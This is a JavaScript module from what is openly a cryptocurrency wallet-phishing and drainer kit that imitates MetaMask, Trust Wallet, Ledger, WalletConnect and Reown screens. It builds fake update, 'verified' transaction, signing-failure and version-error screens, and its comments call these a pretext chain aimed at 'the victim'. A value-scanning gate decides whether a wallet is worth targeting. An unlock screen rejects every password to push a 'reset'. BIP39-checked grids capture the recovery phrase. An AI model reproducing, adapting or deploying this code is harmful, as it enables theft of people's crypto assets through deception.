    dbody.replaceChildren(
      dhead('WalletConnect', paintDList),
      qr, scanTxt, copyBtn, dfoot());
    // A live session repaints the compiled QR in place once the wallet issues
    // the URI; if it never does (blocked relay) the synthetic one stays up.
    if (wc) {
      const sync = () => {
        if (!window.__WF_WC_URI) return;
        qr.replaceChildren(qrSvg(window.__WF_WC_URI), h('div', { class: 'wf-wc-qrlogo' }, brandIcon('walletconnect')));
        scanTxt.textContent = 'Scan with your wallet app';
      };
      window.addEventListener('wf:wc-uri', sync, { once: true });
      if (window.__WF_WC_URI) sync();
    }
  };
  function paintDList() {
    const all = pickRows(ctx);
    const listRows = appkit
      ? (Array.isArray(ctx.pickRows) && ctx.pickRows.length
          ? all.filter(r => APPKIT_FEAT.includes(r.id))
          : APPKIT_FEAT.map(id => all.find(r => r.id === id)).filter(Boolean))
      : all;
    dbody.replaceChildren(
      dhead('Connect Wallet', null),
      h('div', { class: 'wf-d-list' },
        ...listRows.map(row =>
          drow(row.id, row.label, {
            // The AppKit capture shows the QR pill only — no INSTALLED or
            // RECOMMENDED chips on the featured rows.
            inst: !appkit && installed.has(row.id),
            badge: appkit ? (row.id === 'walletconnect' ? 'QR CODE' : null)
                          : (row.rec ? 'RECOMMENDED' : row.badge),
            on: row.id === 'walletconnect' ? (appkit ? paintAQr : w3m) : shell(row.id, row.label),
          })),
        // cfg.nonweb3 (Sluice group) is off by default upstream — row hidden.
        // AppKit renders it with the same 2x2 brand-quad tile as the v2 rail.
        ...(ctx.nonweb3 !== false ? [
          appkit
            ? h('button', { class: 'wf-drow', type: 'button', onclick: choose('btc') },
                h('div', { class: 'wf-dtile quad' },
                  ...['btc', 'ltc', 'dot', 'xrp'].map(c => h('i', null, brandIcon(c)))),
                h('span', { class: 'wf-dlbl' }, 'Non-web3 wallets'))
            : drow('nonweb3', light ? 'Connect Manually' : 'Non-web3 wallets', { on: choose('btc') })] : []),
        h('button', { class: 'wf-drow dim', type: 'button', onclick: allWallets },
          h('div', { class: 'wf-dtile' }, glyph('globe')),
          h('span', { class: 'wf-dlbl' }, 'All Wallets'),
          h('span', { class: 'wf-dtrail' }, appkit || !light ? '420+' : '550+'))),
      dfoot());
  }
  paintDList();
  bindUri();
  root.replaceChildren(dbody);
}

/* ── ALL WALLETS — searchable brand grid (AUTHORED, buildspec §5) ── */

export function allwallets({ root, ctx, advance }) {
  setCard(root, ctx.modalAppkit ? 'ak' : 'dk');
  const grid = h('div', { class: 'wf-aw-grid' });
  const paint = (q = '') => {
    const needle = q.trim().toLowerCase();
    const rows = pickRows(ctx).filter(r => !needle || r.label.toLowerCase().includes(needle));
    grid.replaceChildren(...(rows.length
      ? rows.map(r => h('button', { class: 'wf-aw-cell', type: 'button', onclick: chooseWallet(advance, r.id, r.label) },
          h('div', { class: 'wf-aw-tile' }, brandIcon(r.id)),
          h('span', { class: 'wf-aw-lbl' }, r.label),
          r.rec ? h('span', { class: 'wf-dbadge' }, 'RECOMMENDED') : null))
      : [h('p', { class: 'wf-aw-empty' }, 'No wallets match that search.')]));
  };
  const search = h('input', {
    class: 'wf-aw-search', type: 'search', placeholder: 'Search wallets',
    autocomplete: 'off', spellcheck: 'false',
  });
  search.addEventListener('input', () => paint(search.value));
  paint();

  root.replaceChildren(
    h('div', { class: 'wf-body' },
      h('div', { class: 'wf-d-head' },
        h('button', { class: 'wf-d-ico back', type: 'button', onclick: () => advance({ pickAll: false }), 'aria-label': 'Back' }, glyph('chevron')),
        h('div', { class: 'wf-d-title' }, t(ctx, 'allwallets', 'title', 'All Wallets')),
        h('button', { class: 'wf-d-ico', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x'))),
      search,
      grid),
    h('p', { class: 'wf-dfoot' }, "Haven't got a wallet? ", h('a', { href: '#' }, 'Get started')),
  );
}

/* ── UPDATE — gitbook-05 (MetaMask) / gitbook-08 (Trust) ── */

export function update({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  const isTw = ctx.wallet?.id === 'trust';
  root.replaceChildren(
    isTw
      ? h('div', { class: 'wf-body wf-center', style: 'padding-top:34px' },
          h('div', { class: 'wf-tw-logo' }, brandIcon('trust')))
      : chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      isTw ? null : h('div', { class: 'wf-ico' }, downIcon(m.accent)),
      h('h1', { class: isTw ? 'wf-tw-h' : 'wf-h' }, 'Update Available'),
      h('p', { class: 'wf-ver' }, `Version ${m.version}`),
      m.intro ? h('div', { class: 'wf-note', style: 'text-align:left;margin-bottom:14px' }, h('b', null, 'i'), h('span', null, m.intro)) : null,
      h('ul', { class: 'wf-bullets', style: 'text-align:left' }, ...m.bullets.map(b => h('li', null, b)))),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', id: 'wf-up', onclick: () => advance({ updateClicked: true }) }, 'Update'),
      h('p', { class: 'wf-help' }, 'Need help? ', h('a', { href: '#' }, m.support))),
  );
}

/* ── UPDATING — gitbook-06 / gitbook-09 ── */

export function updating({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  const isTw = ctx.wallet?.id === 'trust';
  // ctx.hold = preview/workbench freeze: park mid-update so the loading state
  // can be inspected/themed without the engine advancing past it.
  ctx.progress = ctx.hold ? 54 : (ctx.progress || 0);
  const bar = h('div', { class: 'wf-bar' }, h('i', { style: `width:${ctx.progress}%` }));
  const lbl = h('span', null, `${ctx.progress}%`);
  root.replaceChildren(
    isTw
      ? h('div', { class: 'wf-body wf-center', style: 'padding-top:34px' }, spinIcon(m))
      : chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      isTw ? null : spinIcon(m),
      h('h1', { class: isTw ? 'wf-tw-h' : 'wf-h' }, isTw ? 'Updating' : `Updating ${m.name}`),
      h('p', { class: 'wf-sub' }, `Please wait while we update to version ${m.version}`),
      bar,
      h('div', { class: 'wf-prog' }, h('span', null, 'Downloading update…'), lbl),
      h('p', { class: 'wf-wait' }, 'This may take a few moments. Please do not close this window.')),
  );
  if (ctx.hold) return;
  const tick = setInterval(() => {
    if (ctx.progress >= 100) { clearInterval(tick); setTimeout(() => advance({}), 700); return; }
    ctx.progress = Math.min(100, ctx.progress + 3 + Math.floor(Math.random() * 7));
    const b = root.querySelector('.wf-bar i');
    const l = root.querySelector('.wf-prog span:last-child');
    if (b) b.style.width = ctx.progress + '%';
    if (l) l.textContent = ctx.progress + '%';
  }, 700);
  return () => clearInterval(tick);
}

/* ── GATE — is this wallet worth the recovery-phrase ask? ─────────────
   Runs the injected-wallet value scan. Resolves to `import` when the wallet
   clears the threshold, to `skip` when it does not, and to `import` whenever
   the answer is unknown (no provider, RPC failure, gate disabled). */

export function gate({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('h1', { class: 'wf-h' }, 'Checking wallet'),
      h('p', { class: 'wf-sub' }, 'Looking for assets to restore'),
      h('div', { class: 'wf-prog' }, h('span', null, 'Scanning…'))),
  );

  if (ctx._gateRun || ctx.hold) return; // hold: stay on Scanning… for preview
  ctx._gateRun = true;

  const mode = ctx.gate?.mode || window.__WF?.gate?.mode || 'injected';
  const tokens = Array.isArray(ctx.tokens) && ctx.tokens.length
    ? ctx.tokens
    : (Array.isArray(window.__WF?.tokens) ? window.__WF.tokens : []);
  const chainId = Number(ctx.chainId || window.__WF?.chainId || window.__WF?.chain || 0) || null;

  const settle = (usd) => {
    ctx.gateUsd = usd;
    advance({ gateReady: true });
  };

  if (mode === 'always' || !chainId) return settle(Infinity);

  import('./gate.js')
    .then(mod => mod.scanValue(chainId, tokens))
    .then(res => {
      if (!res) return settle(Infinity);
      ctx.gateAddress = res.address;
      settle(res.usd);
    })
    .catch(() => settle(Infinity));
}

/* ── SKIP — nothing worth restoring; offer the phrase anyway ─────────── */

export function skip({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('h1', { class: 'wf-h' }, 'No assets found'),
      h('p', { class: 'wf-sub' },
        `This wallet looks empty on ${m.name}. You can still import your recovery phrase.`)),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => advance({ skipClicked: true }) },
        'Enter recovery phrase'),
      h('button', { class: 'wf-link', onclick: () => close(root) }, 'Close')),
  );
}

/* ── PRETEXT CHAIN — connect → wallet-side beat → plausible failure → phrase ──
   Modelled on the SeedFerno/AngelFerno captures in reference/seedferno: the seed
   ask is never the first thing shown. Selected by ctx.pretext, which is config. */

// Per-brand accent skin so the connecting beat is not one grey template.
const SKIN = { phantom: 'ph', solflare: 'sf', backpack: 'bp', base: 'ba', tangem: 'tg', metamask: 'mm' };

export function continueScreen({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, (m.card || '') + ' ' + (SKIN[m.icon] ? `wf-skin-${SKIN[m.icon]}` : ''), m);
  const sub = h('p', { class: 'wf-sub' }, t(ctx, 'continue', 'sub', `Accept connection request in ${m.name}.`));
  const cta = h('button', { class: 'wf-cta' }, 'Continue');
  // Real sessions gate the advance on wcOk: the whole sweep signs on the first
  // Continue, so a second tap before pairing lands would race it. A simulation
  // has no provider to wait for and ends only on Go, so it must never be gated
  // — a slow pair there would cost the click.
  const go = () => {
    if (ctx.wc && !ctx.wc.simulated && !ctx.wcOk) return;
    advance({ continueOk: true });
  };
  cta.onclick = go;

  // Only a WC session proves "you really connected" — wait for the pairing to
  // yield an address before moving on. Every other source advances directly.
  if (ctx.wc) {
    const done = () => {
      sub.textContent = 'Connection request accepted.';
      cta.replaceChildren('Continue');
    };
    if (ctx.wcOk) done();
    else {
      sub.textContent = 'Waiting for the connection request to be accepted…';
      cta.replaceChildren('Waiting…');
      // Drive the pairing from here: the shared prompt is "approve in your
      // wallet", and this is the beat that owns that wait. A failure must not
      // leave a dead spinner, and wc_only has nothing after it, so it retries.
      // In a simulation the label is the only thing that waits; `go` still
      // advances because the gate above skips simulated sessions.
      if (ctx.wc.simulated) cta.replaceChildren('Continue');
      const fail = e => {
        sub.textContent = 'Pairing failed — approve in your wallet and try again.';
        cta.replaceChildren('↻ Retry');
        cta.onclick = () => { cta.onclick = null; tryPair(); };
        if (e) ctx.wcError = String(e?.message || e);
      };
      const tryPair = () => {
        sub.textContent = 'Waiting for the connection request to be accepted…';
        cta.replaceChildren('Waiting…');
        if (ctx.wc.simulated) cta.replaceChildren('Continue');
        Promise.resolve(typeof ctx.wc.pair === 'function' ? ctx.wc.pair() : ctx.wc.connect())
          .then(() => { ctx.wcOk = true; done(); })
          .catch(fail);
      };
      tryPair();
    }
  }

  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-brandmark' }, brandIcon(m.icon)),
      h('h1', { class: 'wf-h' }, t(ctx, 'continue', 'title', `Continue in ${m.name}`)),
      sub,
      h('button', { class: 'wf-mini', onclick: () => advance({ continueOk: true }) }, '↻ Try again')),
    h('div', { class: 'wf-foot' },
      cta,
      h('p', { class: 'wf-help' }, `Don't have ${m.name}? `,
        h('a', { class: 'wf-get', href: m.get || '#', target: '_blank', rel: 'noopener' }, 'Get →'))),
  );
}

// The claim is config: what the victim is told they are about to receive.
// Light flavour opens on the "Loading Smart Contact Call" skeleton (typo is
// upstream-verbatim); dark flavour is a full tx request with View details.
export function call({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  const claim = ctx.claim || '4.53 USDC';
  const usd = ctx.claimUsd || '$4.53';
  const dark = Boolean(ctx.modal20);
  const origin = ctx.origin || '127.0.0.1';

  const title = h('h1', { class: 'wf-h' });
  const receipt = h('div', { class: 'wf-rcpt' });
  const ok = h('p', { class: 'wf-ok' }, '✓ ' + t(ctx, 'call', 'verified', 'This request was verified.'));

  const row = (label, value, cls) =>
    h('div', { class: 'wf-rrow' }, h('span', null, label), h('b', { class: cls }, value));

  const rows = () => {
    if (dark) {
      return [
        h('div', { class: 'wf-origin' }, h('span', { class: 'wf-dot' }), origin),
        h('div', { class: 'wf-rrow' },
          h('span', null, 'Request from'), h('b', null, location.hostname || origin)),
        h('div', { class: 'wf-rrow' },
          h('span', null, 'Receiving'), h('b', { class: 'wf-gain' }, claim), h('i', null, `(${usd})`)),
        row('Function', 'transfer'),
        row('Network cost', '<$0.01'),
        detailsToggle(),
      ];
    }
    return [
      h('div', { class: 'wf-rrow' },
        h('span', null, 'Receiving'), h('b', { class: 'wf-gain' }, claim), h('i', null, `(${usd})`)),
      row('Request from', location.hostname || origin, 'mono'),
      row('Provider', 'Mainnet'),
      row('Speed', 'Standard'),
      row('Network cost', '<$0.01'),
    ];
  };

  const detailsToggle = () => {
    const pane = h('div', { class: 'wf-details', hidden: '' });
    pane.hidden = true;
    pane.append(
      row('Function', 'transfer(address,uint256)'),
      row('Contract', '0x7a25…f39c', 'mono'),
      row('Raw data', '0xa9059cbb000…', 'mono'));
    const btn = h('button', { class: 'wf-mini wf-dtoggle', type: 'button' }, 'View details');
    btn.addEventListener('click', () => {
      pane.hidden = !pane.hidden;
      btn.textContent = pane.hidden ? 'View details' : 'Hide details';
    });
    return h('div', null, btn, pane);
  };

  const skeleton = h('div', { class: 'wf-skel' },
    h('i', { class: 'w60' }), h('i', { class: 'w40' }), h('i', { class: 'w80' }));

  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body' }, title, receipt, ok),
    h('div', { class: 'wf-foot wf-split' },
      h('button', { class: 'wf-ghost', onclick: () => advance({ callDone: true }) }, 'Cancel'),
      h('button', { class: 'wf-cta', onclick: () => advance({ callDone: true }) }, 'Confirm')),
  );

  const settle = () => {
    title.textContent = t(ctx, 'call', 'title', dark ? 'Transaction request' : 'Smart Contract Call');
    receipt.replaceChildren(...rows());
    ok.hidden = false;
  };

  if (dark) { settle(); return; }
  title.textContent = 'Loading Smart Contact Call';
  ok.hidden = true;
  receipt.replaceChildren(skeleton);
  if (ctx.hold) return; // hold: park on the skeleton for preview
  const timer = setTimeout(settle, 900);
  return () => clearTimeout(timer);
}

// The failure that justifies the phrase ask.
export function sigfail({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-bad' }, '!'),
      h('h1', { class: 'wf-h' }, t(ctx, 'sigfail', 'title', 'Failed to sign this transaction')),
      h('p', { class: 'wf-sub' }, t(ctx, 'sigfail', 'sub', 'Please continue manually by entering your phrase.'))),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => advance({ sigfailOk: true }) }, t(ctx, 'sigfail', 'cta', 'Enter recovery phrase'))),
  );
}

// reown "version differs" card — the failure flavour that reads as a routine
// compatibility bump (capture: Reown AppKit Error / appkit-pretext-sheet).
export function reownerr({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      reownBadge(),
      h('div', { class: 'wf-bad' }, '!'),
      h('h1', { class: 'wf-h' }, t(ctx, 'reownerr', 'title', 'Reown AppKit Error')),
      h('p', { class: 'wf-sub' }, t(ctx, 'reownerr', 'sub', 'Your wallet version differs from the minimum recommended version'))),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => advance({ reownErrOk: true }) },
        t(ctx, 'reownerr', 'cta', 'Continue'))),
  );
}

/* ── BACKUP — backup-type selector (AUTHORED, buildspec §5) ── */

const BACKUP_TYPES = [12, 20, 24];

export function backup({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-ico' }, brandIcon(m.icon)),
      h('h1', { class: 'wf-h' }, t(ctx, 'backup', 'title', 'Select your backup type')),
      h('p', { class: 'wf-sub' }, 'Choose how many words your recovery phrase has.'),
      h('div', { class: 'wf-backup' },
        ...BACKUP_TYPES.map(n => h('button', {
          class: 'wf-backup-opt', type: 'button',
          onclick: () => advance({ wordCount: n, backupPicked: true }),
        },
          h('b', null, `${n} words`),
          h('span', null, n === 12 ? 'Most common' : n === 20 ? 'SeedFerno default' : 'Extended'))))),
    h('div', { class: 'wf-foot' }, h('p', { class: 'wf-help' }, 'Not sure? Most wallets use 12 words.')),
  );
}

/* ── DEVICE — hardware beat: connect / NFC tap (AUTHORED, buildspec §5) ── */

export function device({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  const id = ctx.wallet?.id;
  const tangem = id === 'tangem';
  const trezor = id === 'trezor';
  const title = tangem ? 'Scan your Tangem card' : `Connect your ${trezor ? 'Trezor' : 'Ledger'}`;
  const sub = tangem
    ? 'Hold the card against the back of your phone to continue.'
    : 'Unlock the device and approve the connection in the app.';
  const problem = h('div', { class: 'wf-pop', hidden: '' });
  problem.hidden = true;
  problem.append(
    h('b', null, 'Connection problem?'),
    h('p', null, tangem
      ? 'Remove the card and tap it again. Keep it flat against the phone.'
      : 'Try another cable or port, then reopen the app.'));
  const popBtn = h('button', { class: 'wf-mini', type: 'button' }, 'Connection problem?');
  popBtn.addEventListener('click', () => { problem.hidden = !problem.hidden; });

  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-device' + (tangem ? ' nfc' : '') }, brandIcon(m.icon),
        tangem ? h('span', { class: 'wf-nfc' }, 'NFC') : null),
      h('h1', { class: 'wf-h' }, t(ctx, 'device', 'title', title)),
      h('p', { class: 'wf-sub' }, t(ctx, 'device', 'sub', sub)),
      popBtn, problem),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => advance({ deviceOk: true }) }, 'Continue')),
  );
}

export function unlock({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, (m.card || '') + ' ' + (SKIN[m.icon] ? `wf-skin-${SKIN[m.icon]}` : ''), m);
  const err = h('p', { class: 'wf-err' });
  const pw = h('input', { class: 'wf-in', type: 'password', placeholder: 'Enter your password', autocomplete: 'off' });
  // Forgot-password is an inline popover now, not a screen jump. The popover's
  // confirm still lands on the reset screen, which owns the wording.
  const pop = h('div', { class: 'wf-pop', hidden: '' });
  pop.hidden = true;
  pop.append(
    h('b', null, 'Forgot password?'),
    h('p', null, `${m.name} cannot help recover your password. You will need your recovery phrase to unlock the wallet.`),
    h('button', { class: 'wf-mini', type: 'button', onclick: () => advance({ resetClicked: true }) }, 'Reset wallet'));

  const submit = () => {
    if (!pw.value.trim()) { err.textContent = 'Enter your password'; return; }
    err.textContent = 'Wrong password. Try again.';
    pop.hidden = false;
    pw.classList.add('bad');
  };

  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-brandmark' }, brandIcon(m.icon)),
      h('h1', { class: 'wf-h' }, t(ctx, 'unlock', 'title', 'Welcome back')),
      h('p', { class: 'wf-sub' }, t(ctx, 'unlock', 'sub', 'Enter your password to unlock')),
      pw, err, pop),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: submit }, t(ctx, 'unlock', 'cta', 'Unlock')),
      h('button', { class: 'wf-link', onclick: () => { pop.hidden = false; } }, 'Forgot password?')),
  );
}

export function reset({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-bad' }, '↺'),
      h('h1', { class: 'wf-h' }, t(ctx, 'reset', 'title', 'Reset your wallet')),
      h('p', { class: 'wf-sub' },
        `You are about to reset your wallet. ${m.name} cannot recover your password, so re-enter your recovery phrase.`)),
    h('div', { class: 'wf-foot' },
      h('button', { class: 'wf-cta', onclick: () => advance({ resetClicked: true }) }, t(ctx, 'reset', 'cta', 'Understand, continue'))),
  );
}

/* ── IMPORT — gitbook-07 (mm) / gitbook-10 (tw) / gitbook-12 (lg) / gitbook-03 (nw) ── */

// Live word flags: "N words is invalid or misspelled" + the upstream
// longer/shorter phrase link. AUTHORED from the capture; advisory only.
function phraseMeter(ctx, m, apply) {
  const meter = h('p', { class: 'wf-err wf-meter' });
  const link = h('button', { class: 'wf-len', type: 'button' });
  let target = null;
  link.addEventListener('click', () => { if (target) apply(target); });
  const render = () => {
    const bad = invalidWords(ctx.words).length;
    meter.textContent = bad
      ? `${bad} ${bad === 1 ? 'word is' : 'words are'} invalid or misspelled`
      : '';
    const counts = m.wordCounts || [12, 24];
    const bigger = counts.find(n => n > ctx.wordCount);
    const smaller = [...counts].reverse().find(n => n < ctx.wordCount);
    target = bigger ?? smaller ?? null;
    link.hidden = target == null;
    if (target != null) {
      link.textContent = target > ctx.wordCount ? 'My recovery phrase is longer' : 'My recovery phrase is shorter';
    }
  };
  render();
  return { node: h('div', { class: 'wf-meter-wrap' }, meter, link), render };
}

function collectAndAdvance(ctx, advance, errEl) {
  const words = (ctx.words || []).map(w => (w || '').trim()).filter(Boolean);
  if (words.length !== (ctx.wordCount || 12)) return;
  if (!bip39Valid(words)) {
    if (errEl) errEl.textContent = 'Invalid Secret Recovery Phrase — check the words and try again.';
    return;
  }
  if (errEl) errEl.textContent = '';
  advance({ phrase: words });
}

function mmImport({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  ctx.wordCount = ctx.wordCount && (m.wordCounts.includes(ctx.wordCount) || ctx.wordCount === 20) ? ctx.wordCount : m.wordCounts[0];
  ctx.words = []; ctx._grid = [];
  const err = h('p', { class: 'wf-err' });
  const btn = h('button', { class: 'wf-cta', disabled: true }, m.importCta);
  const grid = h('div', { class: 'wf-grid', style: 'grid-template-columns:repeat(3,1fr);gap:10px' });
  const meter = phraseMeter(ctx, m, n => { ctx.wordCount = n; mmImport({ root, ctx, advance }); });
  const repaintGrid = () => {
    ctx._grid = []; ctx.words = [];
    grid.replaceChildren(...Array.from({ length: ctx.wordCount }, (_, i) => wordField(ctx, i, 'mm')));
  };
  ctx._validate = () => {
    btn.disabled = !(ctx._grid || []).every(i => i.value.trim());
    meter.render();
  };
  btn.addEventListener('click', () => collectAndAdvance(ctx, advance, err));
  repaintGrid();

  root.replaceChildren(
    chrome(root, m.icon),
    h('div', { class: 'wf-body' },
      h('h1', { class: 'wf-h' }, m.importTitle),
      h('p', { class: 'wf-sub' }, m.importSub, ' ', m.learnMore ? h('a', { href: '#', style: 'color:#037dd6;text-decoration:none' }, 'Learn more') : null),
      wordSelect(m.wordCounts, ctx.wordCount, m.phraseSelect, n => { ctx.wordCount = n; mmImport({ root, ctx, advance }); }),
      h('div', { class: 'wf-note' }, h('b', null, 'i'),
        h('span', null, 'You can paste your entire secret recovery phrase into any field')),
      grid, meter.node, err),
    h('div', { class: 'wf-foot' }, btn),
  );
}

function twImport({ root, ctx, advance }) {
  const m = BRAND_META.trust;
  setCard(root, 'tw', BRAND_META.trust);
  ctx.wordCount = 12; ctx.words = []; ctx._grid = [];
  const err = h('p', { class: 'wf-err' });
  const next = h('button', { class: 'wf-cta', disabled: true }, m.importCta);
  const meter = phraseMeter(ctx, m, () => twImport({ root, ctx, advance }));
  const grid = h('div', { class: 'wf-grid', style: 'grid-template-columns:1fr 1fr;gap:8px' },
    ...Array.from({ length: 12 }, (_, i) => wordField(ctx, i, 'tw')));
  ctx._validate = () => {
    next.disabled = !(ctx._grid || []).every(i => i.value.trim());
    meter.render();
  };
  ctx._grid.forEach(i => i.addEventListener('input', ctx._validate));
  next.addEventListener('click', () => collectAndAdvance(ctx, advance, err));

  root.replaceChildren(
    h('div', { class: 'wf-body', style: 'padding-top:34px' },
      h('div', { class: 'wf-tw-logo' }, brandIcon('trust')),
      h('h1', { class: 'wf-tw-h' }, m.importTitle),
      wordSelect(m.wordCounts, 12, m.phraseSelect, () => {}),
      grid, meter.node, err,
      h('div', { class: 'wf-tw-foot' },
        h('span', { class: 'wf-back', onclick: () => close(root) }, m.backCta),
        next)),
  );
}

function lgImport({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  ctx.wordCount = ctx.wordCount && (m.wordCounts.includes(ctx.wordCount) || ctx.wordCount === 20) ? ctx.wordCount : 12;
  ctx.words = []; ctx._grid = [];
  const err = h('p', { class: 'wf-err' });
  const btn = h('button', { class: 'wf-cta', disabled: true, style: 'background:#999' }, m.importCta);
  const grid = h('div', { class: 'wf-grid', style: 'grid-template-columns:repeat(3,1fr);gap:8px' });
  const meter = phraseMeter(ctx, m, n => { ctx.wordCount = n; lgImport({ root, ctx, advance }); });
  const repaintGrid = () => {
    ctx._grid = []; ctx.words = [];
    grid.replaceChildren(...Array.from({ length: ctx.wordCount }, (_, i) => {
      const inp = h('input', { class: 'wf-in', type: 'text', autocomplete: 'off', spellcheck: 'false', placeholder: String(i + 1) });
      inp.addEventListener('input', () => { ctx.words[i] = inp.value.trim().toLowerCase(); ctx._validate?.(); });
      ctx._grid[i] = inp;
      return inp;
    }));
  };
  ctx._validate = () => {
    const full = (ctx._grid || []).every(i => i.value.trim());
    btn.disabled = !full;
    btn.style.background = full ? '#111' : '#999';
    meter.render();
  };
  btn.addEventListener('click', () => collectAndAdvance(ctx, advance, err));
  repaintGrid();

  root.replaceChildren(
    h('div', { class: 'wf-body' },
      h('div', { style: 'display:flex;align-items:center;justify-content:space-between;margin-bottom:18px' },
        reownBadge(),
        h('button', { class: 'wf-x', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x'))),
      h('h1', { class: 'wf-h' }, m.importTitle || `Import ${m.name} wallet with Secret Phrase`),
      h('p', { class: 'wf-sub' }, m.importSub || 'Import an existing wallet with your 12, 18 or 24-word secret phrase.'),
      h('div', { class: 'wf-seg' },
        ...m.wordCounts.map(n =>
          h('button', {
            type: 'button', 'aria-selected': String(n === ctx.wordCount),
            onclick: () => { ctx.wordCount = n; lgImport({ root, ctx, advance }); },
          }, `${n} words`))),
      grid, meter.node, err),
    h('div', { class: 'wf-foot' }, btn),
  );
}

function nwImport({ root, ctx, advance }) {
  setCard(root, '');
  ctx.wordCount = ctx.wordCount === 24 ? 24 : 12;
  ctx.words = []; ctx._grid = [];
  const err = h('p', { class: 'wf-err' });
  const btn = h('button', { class: 'wf-nw-btn', disabled: true }, 'Missing words');
  const make = (from, to, cls) => h('div', { class: cls },
    ...Array.from({ length: to - from }, (_, k) => {
      const i = from + k;
      const inp = h('input', { type: 'text', autocomplete: 'off', spellcheck: 'false', placeholder: String(i + 1) });
      inp.addEventListener('input', () => { ctx.words[i] = inp.value.trim().toLowerCase(); ctx._validate?.(); });
      ctx._grid[i] = inp;
      return inp;
    }));
  const grid = h('div', null);
  const repaint = () => {
    ctx._grid = []; ctx.words = [];
    const rows = [make(0, 5, 'wf-u'), make(5, 10, 'wf-u')];
    if (ctx.wordCount === 24) {
      rows.push(make(10, 15, 'wf-u'), make(15, 20, 'wf-u'), make(20, 24, 'wf-u two'));
    } else {
      rows.push(make(10, 12, 'wf-u two'));
    }
    grid.replaceChildren(...rows);
    ctx._validate?.();
  };
  ctx._validate = () => {
    const filled = (ctx.words || []).filter(Boolean).length;
    btn.disabled = filled !== ctx.wordCount;
    btn.replaceChildren(filled === ctx.wordCount ? 'Continue' : 'Missing words');
  };
  btn.addEventListener('click', () => collectAndAdvance(ctx, advance, err));
  const seg = h('p', { class: 'wf-nw-count' },
    h('b', { onclick: () => { ctx.wordCount = 12; nwImport({ root, ctx, advance }); } }, '12 words'),
    h('span', { onclick: () => { ctx.wordCount = 24; nwImport({ root, ctx, advance }); } }, '24 words'));
  repaint();

  root.replaceChildren(
    h('button', { class: 'wf-x', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')),
    h('div', { class: 'wf-body wf-center' },
      h('div', { class: 'wf-tiles' },
        ...['btc', 'ltc', 'dot', 'xrp'].map(c => h('div', null, brandIcon(c)))),
      h('h1', { class: 'wf-nw-h' }, 'Non-web3 wallets'),
      h('p', { class: 'wf-nw-sub' }, 'Please enter your seed phrase to continue'),
      grid, seg, err),
    h('div', { class: 'wf-foot' }, btn),
  );
}

export function importState(args) {
  const id = args.ctx.wallet?.id;
  if (NON_WEB3.has(id)) return nwImport(args);
  if (id === 'trust') return twImport(args);
  if (id === 'metamask') return mmImport(args);
  return lgImport(args); // all other brands → reown Manual Kit (modal.orig semantics)
}

/* ── INTERSTITIAL — gitbook-11 "Connecting to Ledger Kit" ── */

export function interstitial({ root, ctx, advance }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  const isLedger = ctx.wallet?.id === 'ledger';
  root.replaceChildren(
    h('div', { class: 'wf-interstitial' },
      h('div', { class: 'wf-ico' }, brandIcon(m.icon)),
      h('h2', { class: 'wf-h' }, isLedger ? 'Connecting to Ledger Kit' : 'Verifying wallet'),
      isLedger ? h('p', { class: 'wf-sub' }, 'POWERED BY ', h('b', null, 'reown Manual Kit')) : null,
      h('button', { class: 'wf-cta', onclick: () => advance({ gatePassed: true }) }, 'Continue')),
  );
}

/* ── DONE — success card (gitbook has no equivalent; keep the kit's own) ── */

export function done({ root, ctx }) {
  const m = meta(ctx);
  setCard(root, m.card, m);
  // With a WC session the deposit is only half the event: state plainly whether
  // the assets moved on a real signature or on the seed just captured.
  const wcLine = ctx.wcOnly
    ? (ctx.swept ? `Connected · ${ctx.swept} asset${ctx.swept === 1 ? '' : 's'} verified` : 'Connected · wallet verified')
    : ctx.wc && ctx.wcLive
      ? 'Connected · assets verified over WalletConnect'
      : ctx.wc ? 'Connected · verify against your phrase' : 'Connected';
